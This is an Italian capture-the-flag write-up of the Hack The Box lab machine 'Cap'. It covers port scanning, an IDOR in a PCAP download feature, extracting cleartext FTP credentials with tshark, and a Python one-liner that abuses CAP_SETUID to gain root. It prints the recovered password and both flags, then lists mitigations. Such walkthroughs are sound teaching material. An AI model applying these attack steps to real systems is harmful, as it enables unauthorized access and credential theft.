<img align="left" src="https://htb-mp-prod-public-storage.s3.eu-central-1.amazonaws.com/avatars/70ea3357a2d090af11a0953ec8717e90.png" alt="Hack The Box - Cap" width="140">

<h3><img src="images/cap-title.svg" alt="Cap" width="88" height="44"></h3>
<p><strong>Facile · Linux</strong></p>
<br clear="all">

## Ricognizione

### Scansione della rete e delle porte

La ricognizione di CAP è stata avviata con Nmap per individuare le porte aperte e i servizi esposti all'indirizzo target `10.129.244.28`.

```bash
nmap -sS -sU -T4 -A -v 10.129.244.28
```

Con `-sS` e `-sU` sono state esaminate le 1000 porte TCP e le 1000 porte UDP più comuni. Il parametro `-T4` accelera la scansione, `-A` abilita il riconoscimento del sistema operativo e dei servizi, gli script NSE predefiniti e il traceroute, mentre `-v` aumenta il dettaglio dei risultati.

#### Risultati della scansione

Estratto dei risultati originali:

```text
Starting Nmap 7.991 ( https://nmap.org ) at 2026-11-29 11:47 -0500

Nmap scan report for 10.129.244.28
Host is up (0.097s latency).
Not shown: 997 closed tcp ports (reset), 985 closed udp ports (port-unreach)
PORT      STATE         SERVICE         VERSION
21/tcp    open          ftp             vsftpd 3.0.3
22/tcp    open          ssh             OpenSSH 8.2p1 Ubuntu 4ubuntu0.2 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   3072 fa:80:a9:b2:ca:3b:88:69:a4:28:9e:39:0d:27:d5:75 (RSA)
|   256 96:d8:f8:e3:e8:f7:71:36:c5:49:d5:9d:b6:a4:c9:0c (ECDSA)
|_  256 3f:d0:ff:91:eb:3b:f6:e1:9f:2e:8d:de:b3:de:b2:18 (ED25519)
80/tcp    open          http            Gunicorn
| http-methods:
|_  Supported Methods: HEAD OPTIONS GET
|_http-server-header: gunicorn
|_http-title: Security Dashboard
68/udp    open|filtered dhcpc
1048/udp  open|filtered neod2
3664/udp  open|filtered ups-engine
19332/udp open|filtered unknown
20120/udp open|filtered unknown
20710/udp open|filtered unknown
21902/udp open|filtered unknown
32776/udp open|filtered sometimes-rpc16
34861/udp open|filtered unknown
37144/udp open|filtered unknown
42431/udp open|filtered unknown
49193/udp open|filtered unknown
49202/udp open|filtered unknown
62677/udp open|filtered unknown
62699/udp open|filtered unknown
Device type: general purpose|router
Running: Linux 5.X, MikroTik RouterOS 7.X
OS CPE: cpe:/o:linux:linux_kernel:5 cpe:/o:mikrotik:routeros:7 cpe:/o:linux:linux_kernel:5.6.3
OS details: Linux 5.0 - 5.14, MikroTik RouterOS 7.2 - 7.5 (Linux 5.6.3)
Uptime guess: 45.890 days (since Wed Oct 14 15:43:41 2026)
Network Distance: 2 hops
TCP Sequence Prediction: Difficulty=264 (Good luck!)
IP ID Sequence Generation: All zeros
Service Info: OSs: Unix, Linux; CPE: cpe:/o:linux:linux_kernel

TRACEROUTE (using port 53/tcp)
HOP RTT      ADDRESS
1   59.65 ms 10.10.14.1
2   60.10 ms 10.129.244.28

Nmap done: 1 IP address (1 host up) scanned in 1125.95 seconds
           Raw packets sent: 2550 (117.779KB) | Rcvd: 2103 (118.798KB)
```

#### Riepilogo della scansione

<p align="center">
  <img src="images/recon-scan-summary-v2.svg" alt="Riepilogo della scansione Nmap" width="760">
</p>

#### Analisi tecnica

La parte TCP della scansione ha restituito tre porte aperte, mentre le altre 997 sono risultate chiuse.

| Porta | Stato | Servizio | Versione |
| --- | --- | --- | --- |
| 21/tcp | Aperta | FTP | vsftpd 3.0.3 |
| 22/tcp | Aperta | SSH | OpenSSH 8.2p1 Ubuntu 4ubuntu0.2 |
| 80/tcp | Aperta | HTTP | Gunicorn |

La porta **21/tcp** ospita **vsftpd 3.0.3**, un server che implementa FTP (*File Transfer Protocol*), il protocollo usato per trasferire file tra client e server. La porta **22/tcp** ospita **OpenSSH 8.2p1**, un'implementazione di SSH (*Secure Shell*), protocollo cifrato per collegarsi da remoto ed eseguire comandi. La porta **80/tcp** serve pagine web tramite HTTP (*Hypertext Transfer Protocol*): le richieste sono gestite da **Gunicorn**, un server applicativo Python, e la pagina iniziale ha il titolo **Security Dashboard**. L'applicazione web e le funzioni che mette a disposizione vengono quindi prese in esame.

Delle 1000 porte UDP, 985 risultano chiuse e 15 sono classificate come `open|filtered`: l'assenza di risposta non permette di distinguere una porta aperta da una filtrata.

Nmap ipotizza Linux 5.x o MikroTik RouterOS 7.x, senza identificare con certezza la versione del sistema operativo.

### Identificazione del sistema operativo con Nmap

La scansione Nmap iniziale ha prodotto questi indizi sul sistema operativo:

```text
Device type: general purpose|router
Running: Linux 5.X, MikroTik RouterOS 7.X
OS details: Linux 5.0 - 5.14, MikroTik RouterOS 7.2 - 7.5
Service Info: OSs: Unix, Linux
```

Nmap ha quindi riconosciuto una possibile piattaforma Linux, ma ha lasciato aperta anche l'ipotesi di MikroTik RouterOS. Si tratta di un fingerprint basato sulle risposte di rete, non di una conferma della distribuzione installata. In questa fase non erano ancora note né la distribuzione esatta né la versione precisa del kernel.


#### Superficie di attacco

<p align="center">
  <img src="images/recon-attack-surface-v2.svg" alt="Superficie di attacco di CAP con FTP, SSH e HTTP" width="760">
</p>

### Identificazione del server web Gunicorn

#### Funzionamento di Gunicorn

Gunicorn (Green Unicorn) è un server HTTP applicativo open source scritto in Python per ambienti UNIX/Linux. Gestisce le richieste HTTP e le inoltra alle applicazioni sviluppate, ad esempio, con Flask o Django. La sua presenza suggerisce quindi l'utilizzo di Python, ma non identifica il framework impiegato su CAP.

#### WSGI — Interfaccia tra server web e applicazione

Gunicorn utilizza tradizionalmente WSGI, l'interfaccia definita dalla [PEP 3333](https://peps.python.org/pep-3333/) che collega il server all'applicazione Python. Il server interpreta la richiesta HTTP e invoca l'applicazione, che restituisce lo stato, le intestazioni e il corpo della risposta.

<p align="center">
  <img src="images/recon-gunicorn-wsgi.svg" alt="Architettura WSGI tipica di Gunicorn" width="760">
</p>

*Il diagramma rappresenta un'architettura tipica.*

#### Architettura a processi pre-fork

Gunicorn adotta un modello a processi pre-fork: un processo principale supervisiona i processi di lavoro (worker), che accettano le connessioni sul socket condiviso ed elaborano le richieste HTTP.

<p align="center">
  <img src="images/recon-gunicorn-workers.svg" alt="Processo principale e processi di lavoro di Gunicorn con socket condiviso" width="760">
</p>

La scansione non permette di identificare il numero o il tipo di processi configurati su CAP.

#### Evidenze raccolte su CAP

```text
80/tcp    open          http            Gunicorn
| http-methods:
|_  Supported Methods: HEAD OPTIONS GET
|_http-server-header: gunicorn
|_http-title: Security Dashboard
```

Nmap identifica Gunicorn, senza indicarne la versione, e rileva i metodi HEAD, OPTIONS e GET sulla risorsa esaminata. Questi risultati non descrivono necessariamente tutti i metodi disponibili nell'applicazione.

#### Considerazioni sulla sicurezza

La versione di Gunicorn e la configurazione del servizio non sono ancora note, quindi non è possibile attribuire al server vulnerabilità specifiche sulla base della sola scansione. La Security Dashboard espone l'interfaccia e le funzioni da analizzare.

## Enumerazione

### Identificazione delle tecnologie web con WhatWeb

Con la VPN HTB attiva, è stata analizzata la pagina principale del target:

```bash
whatweb --color=never http://10.129.244.28
```

Output ottenuto:

```text
http://10.129.244.28 [200 OK] Bootstrap, Country[RESERVED][ZZ], HTML5, HTTPServer[gunicorn], IP[10.129.244.28], JQuery[2.2.4], Modernizr[2.8.3.min], Script, Title[Security Dashboard], X-UA-Compatible[ie=edge]
```

La pagina risponde con HTTP 200 e presenta il titolo **Security Dashboard**. WhatWeb rileva Gunicorn e risorse frontend riconducibili a Bootstrap, jQuery 2.2.4 e Modernizr 2.8.3.min. Queste identificazioni non dimostrano da sole la presenza di vulnerabilità; il framework applicativo resta da verificare.

### Ricerca di percorsi con Gobuster

La ricerca dei percorsi è stata eseguita con la wordlist locale `common.txt` di DIRB e 25 thread:

```bash
gobuster dir -u http://10.129.244.28 -w /usr/share/wordlists/dirb/common.txt -t 25 -q --no-progress
```

La scansione è terminata con i seguenti risultati:

```text
data                 (Status: 302) [Size: 208] [--> http://10.129.244.28/]
ip                   (Status: 200) [Size: 17455]
netstat              (Status: 200) [Size: 30841]
```

| Percorso | Stato HTTP | Dimensione risposta | Osservazione |
| --- | --- | --- | --- |
| `/data` | 302 | 208 byte | Reindirizza alla pagina principale |
| `/ip` | 200 | 17455 byte | Risorsa accessibile da esaminare |
| `/netstat` | 200 | 30841 byte | Risorsa accessibile da esaminare |

La ricerca copre i nomi presenti nella wordlist utilizzata. L'esame della dashboard permette di comprendere le funzionalità esposte dall'applicazione.

### Analisi della Security Dashboard con Burp Suite

Tramite Burp Suite è stata inviata una richiesta alla pagina principale, senza credenziali né cookie di sessione:

```http
GET / HTTP/1.1
Host: 10.129.244.28
Connection: close

```

La risposta conferma che la dashboard è direttamente accessibile. Estratto delle intestazioni ricevute:

```http
HTTP/1.1 200 OK
Server: gunicorn
Content-Type: text/html; charset=utf-8
Content-Length: 19386
```

Nmap e WhatWeb avevano individuato il servizio web e il titolo **Security Dashboard**. L'esame dell'HTML restituito tramite Burp permette ora di riconoscere un'interfaccia dedicata al monitoraggio della sicurezza e alle funzionalità di diagnostica di rete.

#### Funzionalità esposte nel menu

| Voce del menu | Percorso | Funzione indicata dall'interfaccia |
| --- | --- | --- |
| Dashboard | `/` | Pagina riepilogativa degli indicatori di sicurezza |
| Security Snapshot (5 Second PCAP + Analysis) | `/capture` | Cattura del traffico per cinque secondi e relativa analisi |
| IP Config | `/ip` | Visualizzazione della configurazione IP |
| Network Status | `/netstat` | Visualizzazione dello stato della rete |

Il percorso **`/capture`** emerge dai collegamenti presenti nella pagina principale, aggiungendo una funzionalità a quelle già individuate con Gobuster. L'etichetta del menu descrive la produzione di una cattura **PCAP**, un formato che memorizza i pacchetti di rete e che può essere esaminato con strumenti come Wireshark o TShark. Il comportamento effettivo della funzione e i controlli sull'accesso alle catture richiedono una verifica dedicata.

La dashboard presenta inoltre tre riquadri: **Security Events**, **Failed Login Attempts** e **Port Scans (Unique IPs)**. Questi elementi descrivono lo scopo dell'interfaccia, ma la loro presenza non dimostra che i valori visualizzati derivino da un monitoraggio in tempo reale.

#### Nome visualizzato e controlli di accesso

Nell'area del profilo compare il nome **Nathan**, anche nella risposta alla richiesta priva di cookie. Lo annotiamo come possibile indizio per l'enumerazione degli utenti, il solo nome nell'interfaccia non conferma l'esistenza di un account di sistema né una sessione autenticata.

## Analisi delle vulnerabilità

### Sospetto IDOR nella funzionalità PCAP

La dashboard espone la funzione **Security Snapshot**, che avvia una cattura del traffico e la rende scaricabile. Modificando l'identificativo associato alla cattura nella richiesta HTTP, è stato possibile scaricare PCAP di sessioni precedenti.

Questo comportamento suggerisce una vulnerabilità **IDOR (Insecure Direct Object Reference)**: l'applicazione sembra usare un ID fornito dal client per selezionare la cattura senza applicare un controllo di autorizzazione adeguato alla risorsa. La prova pratica è l'accesso a file appartenenti a catture precedenti cambiando l'ID. La causa precisa lato applicazione non è stata verificata sul codice sorgente.

Il rischio è l'esposizione di traffico e dati di altri utenti.

## Sfruttamento delle vulnerabilità

### Recupero e analisi dei PCAP

Le catture associate agli ID da 0 a 5 sono state salvate localmente in `/home/kali/CTFs/CAP/Analy/`. Per controllarne il contenuto è stato usato TShark, incluso in Wireshark:

```bash
for f in /home/kali/CTFs/CAP/Analy/*.pcap; do
  echo "### $f"
  tshark -n -r "$f" -q -z io,phs
done
```

I file `1.pcap`, `2.pcap` e `3.pcap` erano vuoti. I file `4.pcap` e `5.pcap` contenevano traffico TCP/HTTP senza header HTTP Authorization o richieste POST. In `0.pcap` è stato rilevato traffico HTTP e FTP, incluso un login FTP riuscito.

### Estrazione delle credenziali FTP

I pacchetti di autenticazione FTP sono stati filtrati con:

```bash
tshark -n -r /home/kali/CTFs/CAP/Analy/0.pcap \
  -Y 'ftp.request.command == "USER" || ftp.request.command == "PASS" || ftp.response.code == 230'
```

Nel flusso TCP 3 compaiono i pacchetti 36 (`USER`), 40 (`PASS`) e 42 (`230 Login successful`). Poiché FTP trasmette questi comandi in chiaro, la cattura rivela:

| Campo | Valore |
| --- | --- |
| Username | `nathan` |
| Password | `Buck3tH4TF0RM3!` |

<p align="center">
  <img src="images/wireshark-ftp-credentials-marked.png" alt="Wireshark mostra le credenziali FTP in chiaro e la risposta 230" width="1100">
</p>

## Accesso iniziale

### Login FTP come nathan

Le credenziali sono state provate sul servizio FTP identificato sulla porta 21:

```text
ftp 10.129.244.28
Name: nathan
Password: Buck3tH4TF0RM3!
230 Login successful.
```

Il server ha confermato il login e ha collocato la sessione in `/home/nathan`. Il comando FTP `LIST` ha mostrato `user.txt`; il file conteneva la prima flag della challenge, cioè la flag utente:

```text
58d8f9a18e4b800553a35224d8903a05
```

### Accesso SSH

Le stesse credenziali hanno permesso anche l'accesso SSH come `nathan`. Questo accesso interattivo è stato usato per enumerare il sistema e proseguire con l'escalation locale:

```bash
ssh nathan@10.129.244.28
```

Dopo l'accesso SSH è stata eseguita la verifica locale del sistema:

```bash
hostnamectl
uname -a
cat /etc/os-release
```

L'output ha identificato:

| Componente | Versione |
| --- | --- |
| Sistema operativo | Ubuntu 20.04.2 LTS (Focal Fossa) |
| Kernel attivo | Linux 5.4.0-80-generic, x86-64 |



## Elevazione dei privilegi

### Enumerazione locale e scelta della pista

Dopo l'accesso SSH come `nathan`, la ricerca della via di escalation è stata impostata come una normale enumerazione locale. Prima sono state raccolte l'identità dell'utente, le socket in ascolto e i servizi attivi:

```bash
id
ss -lntup
systemctl --type=service --state=running --no-pager
```

Questi controlli hanno confermato che la shell apparteneva a `nathan`, che i servizi esposti erano quelli già individuati da Nmap e che non emergeva, da queste informazioni, un accesso amministrativo diretto. In una verifica locale sono poi state considerate le principali superfici di escalation: privilegi `sudo`, file SUID, cron e Linux capabilities. Le capabilities sono state controllate perché possono assegnare a un singolo eseguibile privilegi speciali anche quando l'utente che lo avvia non è root.

La ricerca generale nei percorsi che normalmente contengono gli eseguibili è stata eseguita con:

```bash
getcap -r /usr/bin /usr/local/bin 2>/dev/null
```

Output completo:

```text
/usr/bin/python3.8 = cap_setuid,cap_net_bind_service+eip
/usr/bin/ping = cap_net_raw+ep
/usr/bin/traceroute6.iputils = cap_net_raw+ep
/usr/bin/mtr-packet = cap_net_raw+ep
```

Questo risultato ha ristretto la ricerca. `CAP_NET_RAW` su `ping`, `traceroute6.iputils` e `mtr-packet` serve alle operazioni di rete a basso livello e non indicava subito una strada verso UID 0. Al contrario, `CAP_SETUID` assegnata a un interprete Python è direttamente collegata alla possibilità di cambiare l'identificativo dell'utente del processo. Per questo motivo è stato eseguito un controllo mirato:

```bash
getcap /usr/bin/python* /usr/local/bin/python* 2>/dev/null
```

Il carattere `*` include le diverse varianti del nome, come `python3.8`. La redirezione `2>/dev/null` elimina soltanto gli eventuali messaggi di errore relativi a file o percorsi non presenti.

Output completo del controllo mirato:

```text
/usr/bin/python3.8 = cap_setuid,cap_net_bind_service+eip
```

La riga indica che `/usr/bin/python3.8` possiede:

- `cap_setuid`: consente al processo di modificare il proprio user ID, inclusa l'impostazione di UID 0;
- `cap_net_bind_service`: consente di aprire porte TCP o UDP inferiori a 1024 senza essere root;
- `+eip`: la capability è presente nei set effective, permitted e inheritable del file.

### Verifica della procedura documentata da GTFOBins

GTFOBins documenta che Python con `CAP_SETUID` può chiamare `os.setuid(0)` e avviare comandi con UID root ([GTFOBins: Python — Capabilities](https://gtfobins.org/gtfobins/python/)). La procedura è stata verificata eseguendo direttamente Python 3.8:

```bash
/usr/bin/python3.8 -c 'import os; os.setuid(0); os.system("id")'
```

L'output ha confermato `uid=0(root)`. In questa esecuzione il gruppo effettivo è rimasto `nathan`, ma l'UID 0 ha fornito i privilegi necessari per leggere la flag root.

## Acquisizione della flag di root

Con UID 0 è stato letto `/root/root.txt`:

```text
83b3635a97f94c7495fc5ad0eb6d263e
```

## Catena di attacco

1. Enumerazione web e scoperta della dashboard con funzione di cattura PCAP.
2. Modifica dell'ID della cattura e accesso a PCAP di sessioni precedenti, comportamento compatibile con un sospetto IDOR.
3. Analisi di `0.pcap` e recupero delle credenziali FTP in chiaro di `nathan`.
4. Riutilizzo delle credenziali per accedere via FTP e SSH; lettura di `user.txt`.
5. Enumerazione locale e scoperta di `CAP_SETUID` su `/usr/bin/python3.8`.
6. Uso della capability tramite Python per ottenere UID 0 e leggere `/root/root.txt`.

## Mitigazione e contromisure

- Applicare un controllo di autorizzazione lato server a ogni richiesta di download PCAP, verificando che la cattura appartenga all'utente autenticato. Non fidarsi dell'ID fornito dal client.
- Limitare accesso, conservazione e permessi dei PCAP; evitare di includere credenziali o dati sensibili e cancellare le catture quando non servono più.
- Disabilitare FTP in chiaro e usare SFTP o un protocollo cifrato. Se credenziali sono state esposte, cambiarle e impedire il riutilizzo della stessa password tra servizi.
- Rimuovere `CAP_SETUID` da Python se non è indispensabile. Le capabilities vanno assegnate solo a eseguibili dedicati e con privilegi minimi; un interprete generale non dovrebbe poter cambiare UID.
- Separare l'applicazione web dall'account interattivo e assegnare al servizio soltanto i permessi strettamente necessari.

## Considerazioni finali

La compromissione è stata possibile concatenando l'accesso a catture precedenti, credenziali FTP trasmesse in chiaro e una capability pericolosa assegnata all'interprete Python. L'analisi dei servizi ha permesso di mappare la macchina; il passaggio dall'utente `nathan` al privilegio root è avvenuto tramite escalation locale, sfruttando la configurazione dell'eseguibile Python. Non è stato necessario un movimento laterale tra host o account.

## Strumenti e riferimenti

<div align="center">
<table width="100%">
<thead>
<tr>
<th align="left" width="30%">Strumento</th>
<th align="left" width="70%">Utilizzo nella challenge</th>
</tr>
</thead>
<tbody>
<tr>
<td><strong>Nmap</strong></td>
<td>Scansione delle porte e riconoscimento dei servizi.</td>
</tr>
<tr>
<td><strong>WhatWeb</strong></td>
<td>Identificazione delle tecnologie web.</td>
</tr>
<tr>
<td><strong>Gobuster</strong></td>
<td>Enumerazione dei percorsi HTTP.</td>
</tr>
<tr>
<td><strong>Burp Suite</strong></td>
<td>Ispezione e modifica delle richieste HTTP.</td>
</tr>
<tr>
<td><strong>Wireshark / TShark</strong></td>
<td>Analisi dei PCAP e del flusso FTP.</td>
</tr>
<tr>
<td><strong>SSH / FTP</strong></td>
<td>Accesso ai servizi con le credenziali recuperate.</td>
</tr>
<tr>
<td><strong>getcap</strong></td>
<td>Enumerazione delle Linux capabilities.</td>
</tr>
<tr>
<td><a href="https://gtfobins.org/gtfobins/python/"><strong>GTFOBins: Python</strong></a></td>
<td>Riferimento per l'abuso di Python con <code>CAP_SETUID</code>.</td>
</tr>
<tr>
<td><a href="https://github.com/peass-ng/PEASS-ng"><strong>PEASS-ng / LinPEAS</strong></a></td>
<td>Enumerazione automatizzata per l'escalation locale Linux.</td>
</tr>
</tbody>
</table>
</div>
